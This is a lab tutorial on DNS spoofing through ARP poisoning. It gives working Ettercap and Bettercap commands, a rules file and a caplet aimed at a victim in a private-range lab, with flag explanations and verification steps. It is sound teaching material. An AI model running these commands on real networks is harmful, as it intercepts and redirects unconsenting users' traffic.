# DNS Spoofing — Tool Usage (Ettercap + Bettercap)

Uses the same IP scheme as `01-theory-and-lab-setup.md`: attacker `192.168.1.50`, victim `192.168.1.10`, gateway `192.168.1.1`, spoofed domain `example.com`.

Read `01-theory-and-lab-setup.md` first — in particular, every IP that appears in a spoofing *rule* below (the "answer" IP) is the **attacker's own IP, `192.168.1.50`**, for the reasons explained there. It is never the victim's IP.

---

## Part A: Ettercap

### A.1 — The rules file (shared by both GUI and CLI methods)

Before doing anything else, edit Ettercap's DNS spoofing rules file as root:

```
/etc/ettercap/etter.dns
```

Add:

```
example.com      A   192.168.1.50
*.example.com    A   192.168.1.50
```

Reading this line by line:

- **Column 1** (`example.com`) — the hostname you are intercepting queries for. This must match, character for character, what the victim's browser actually queries (which is why the wildcard line below is needed separately).
- **Column 2** (`A`) — the DNS record *type* you are forging an answer for. `A` means an IPv4 address record — this is what a normal web browser asks for first. (If you also wanted to intercept IPv6 lookups you would add a parallel `AAAA` line; otherwise a dual-stack victim may simply use IPv6 and bypass your spoof entirely — see the troubleshooting table in `01-theory-and-lab-setup.md`.)
- **Column 3** (`192.168.1.50`) — the IP address Ettercap will claim is the answer. As covered above, this is the **attacker's own machine**, because that's where the fake/cloned web server from `01-theory-and-lab-setup.md` section 6 is listening.
- **The wildcard line** (`*.example.com`) — without this second line, only the bare domain `example.com` is spoofed. A victim who is actually sent to `www.example.com` (the far more common real-world case, since browsers and redirects frequently add the `www.` prefix) would resolve normally via the real DNS server and never see your fake page at all. Always include both lines.

### A.2 — GUI method

1. Launch with root privileges: `sudo ettercap -G`
2. **Sniff → Unified sniffing** → select the interface facing the LAN (e.g. `eth0`, the interface on the attacker machine `192.168.1.50`) → confirm.
3. **Hosts → Scan for hosts** — Ettercap ARP-scans the subnet and builds a host list.
4. **Hosts → Host list** — select the victim's IP (`192.168.1.10`), click **Add to Target 1**; select the gateway's IP (`192.168.1.1`), click **Add to Target 2**. Target 1 and Target 2 are the two endpoints of the MITM — order matters only in that both must be set, one each.
5. **Mitm → ARP poisoning** → check **Sniff remote connections** → confirm. Ettercap now continuously sends forged ARP replies to both targets, every few seconds, to keep their ARP caches poisoned (ARP cache entries expire on their own after a timeout, so this has to be ongoing, not a one-shot).
6. **Plugins → Manage plugins** → double-click **dns_spoof** to activate it. This plugin reads the rules file from step A.1 at the moment it is activated — if you edit the rules file *after* activating the plugin, deactivate and reactivate it to force a reload.
7. **Start → Start sniffing**. Watch the bottom log pane for lines like `dns_spoof: A 192.168.1.10 <example.com> spoofed to 192.168.1.50` confirming each hit — this line tells you victim `192.168.1.10` asked about `example.com` and was handed the fake answer `192.168.1.50`.

### A.3 — CLI method

```bash
sudo ettercap -T -q -i eth0 -M arp:remote /192.168.1.10// /192.168.1.1// -P dns_spoof
```

| Flag | Meaning |
|---|---|
| `-T` | Text-based (ncurses-free) interface — no mouse interaction, suitable for terminal/scripted use and for pasting into a report. |
| `-q` | Quiet mode; suppresses printing of every captured packet's raw payload, so the spoof-hit log lines above don't get buried. |
| `-i eth0` | Interface to sniff and inject on — this must be the interface on the **attacker's** machine (`192.168.1.50`) that's connected to the lab's virtual switch, not a management/NAT-only interface. |
| `-M arp:remote` | MITM method = ARP poisoning. The `remote` modifier matters specifically because without it, Ettercap only poisons traffic *between* the two listed targets — with it, it also captures traffic the victim sends onward to the internet (which is what carries DNS queries to upstream resolvers), since that traffic is "remote" relative to the two targets' direct conversation. |
| `/192.168.1.10//` | **Target 1 = the victim.** Syntax is `/IP/PORT/MAC/` with fields left empty to mean "any." Here only the IP is specified. |
| `/192.168.1.1//` | **Target 2 = the gateway.** Same empty-field meaning. |
| `-P dns_spoof` | Load the `dns_spoof` plugin at startup — equivalent to the manual activation step A.2.6 above, and reads the same `/etc/ettercap/etter.dns` file. |

Useful companion flags:

- `-w capture.pcap` — write everything sniffed to a pcap file, so you can later open it in Wireshark and show the forged DNS response packet itself (filter: `dns and ip.src == 192.168.1.50`) as evidence in a write-up.
- `-L logfile` — log Ettercap's own text output (including every spoof hit) to a file, separate from the raw packet capture.

### A.4 — Verifying it actually worked

From the attacker machine, in a second terminal, while the attack is running:

```bash
sudo tcpdump -i eth0 port 53
```

You are looking for two things, in order, for the same query:
1. The victim's outgoing query (source `192.168.1.10`, destination port 53).
2. Your forged reply appearing with source `192.168.1.1` or whatever address the spoof plugin uses to disguise itself as the real resolver — arriving at the victim **before** any reply from the genuine upstream server does.

From the victim machine, confirm the resolved address directly:

```bash
nslookup example.com
```
If the attack is working, this should return `192.168.1.50`, not the real public IP of `example.com`.

---

## Part B: Bettercap

Bettercap is the modern, actively maintained successor to Ettercap, built around small composable modules and a scripting layer (caplets) instead of one monolithic tool.

### B.1 — Interactive session

```bash
sudo bettercap -iface eth0
```

Inside the interactive shell:

```
net.probe on
net.recon on
set arp.spoof.targets 192.168.1.10
arp.spoof on
set dns.spoof.domains example.com, *.example.com
set dns.spoof.address 192.168.1.50
dns.spoof on
```

Line by line:

| Command | Meaning |
|---|---|
| `net.probe on` | Actively sends ARP and mDNS probes onto the LAN to force hosts to reveal themselves, populating the host list faster than passive listening alone. |
| `net.recon on` | Passive network discovery — continuously updates the internal host list as it naturally observes traffic. |
| `set arp.spoof.targets 192.168.1.10` | Restricts ARP spoofing to this one victim IP. **This is the single most important safety setting in a shared lab** — leaving it unset makes Bettercap spoof the *entire subnet* at once, which on a real/shared network is both extremely noisy (easy to detect) and affects machines you never intended to target. |
| `arp.spoof on` | Starts ARP poisoning. Unlike Ettercap's two explicit targets, Bettercap automatically treats the configured target(s) and the detected gateway as the two ends of the MITM — you don't separately declare the gateway here because Bettercap already found it during `net.recon`. |
| `set dns.spoof.domains example.com, *.example.com` | Comma-separated allow-list of domains the spoofing module should intercept. Functionally identical in purpose to the two lines in Ettercap's `etter.dns` file — including the bare domain **and** the wildcard for the same subdomain-matching reason described in Part A.1. Without this set at all, `dns.spoof` answers *every* DNS query it sees, which is far noisier and easier for a victim/IDS to notice. |
| `set dns.spoof.address 192.168.1.50` | The IP address returned in every forged answer — again, the **attacker's own machine**, for the exact reason given in `01-theory-and-lab-setup.md` section 4. If this is left unset, Bettercap defaults to using the attacker's own detected interface IP automatically — but setting it explicitly is better practice for a lab write-up, since it makes the intent visible in the command itself. |
| `dns.spoof on` | Activates the module — from this point on, matching queries get the forged answer. |

### B.2 — Non-interactive (scripted) one-liner

Useful when you want to re-run the exact same lab setup repeatedly without retyping:

```bash
sudo bettercap -iface eth0 -eval "set arp.spoof.targets 192.168.1.10; set dns.spoof.domains example.com, *.example.com; set dns.spoof.address 192.168.1.50; net.probe on; arp.spoof on; dns.spoof on"
```

`-eval "..."` runs the given semicolon-separated commands immediately at startup, in order, instead of requiring you to type them one by one into the interactive shell.

### B.3 — Caplet form (recommended for documenting a reusable lab setup)

A caplet is just a saved script of Bettercap commands — this is the form worth committing to a GitHub repo alongside these notes, since anyone (including future-you) can re-run the exact lab setup with one command.

`dns-spoof.cap`:
```
set arp.spoof.targets 192.168.1.10
set dns.spoof.domains example.com, *.example.com
set dns.spoof.address 192.168.1.50
net.probe on
arp.spoof on
dns.spoof on
```

Run with:
```bash
sudo bettercap -iface eth0 -caplet dns-spoof.cap
```

### B.4 — Verifying it worked

Same approach as Ettercap: `tcpdump -i eth0 port 53` on the attacker machine, and `nslookup example.com` on the victim machine, expecting `192.168.1.50` back. Bettercap also prints its own hit confirmations directly in its session log (visible in the interactive shell or wherever `-eval`/caplet output is redirected), in the form `dns.spoof address for example.com spoofed to 192.168.1.50`.
